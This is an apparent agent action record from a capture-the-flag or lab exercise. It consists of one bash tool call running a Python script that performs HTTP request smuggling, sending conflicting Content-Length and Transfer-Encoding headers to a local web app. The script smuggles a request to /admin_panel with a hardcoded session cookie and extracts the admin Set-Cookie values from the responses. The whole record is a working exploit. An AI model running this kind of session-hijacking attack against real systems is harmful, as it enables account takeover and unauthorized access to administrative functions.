# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.8)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# 1) capture admin session cookie: smuggle /admin_panel, victim request (or follow) sees Set-Cookie\nbuf=smug('GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE+'\\r\\nConnection: keep-alive\\r\\n\\r\\n','GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n')\nopen('/tmp/hrs_admin_cap.bin','wb').write(buf)\nprint('LEN',len(buf))\nfor m in re.finditer(rb'Set-Cookie: session=([^;\\r\\n]+)', buf):\n    print('SETCOOKIE', m.group(1))\nEOF"},"identifier":"smuggle_admin_capture"}
```

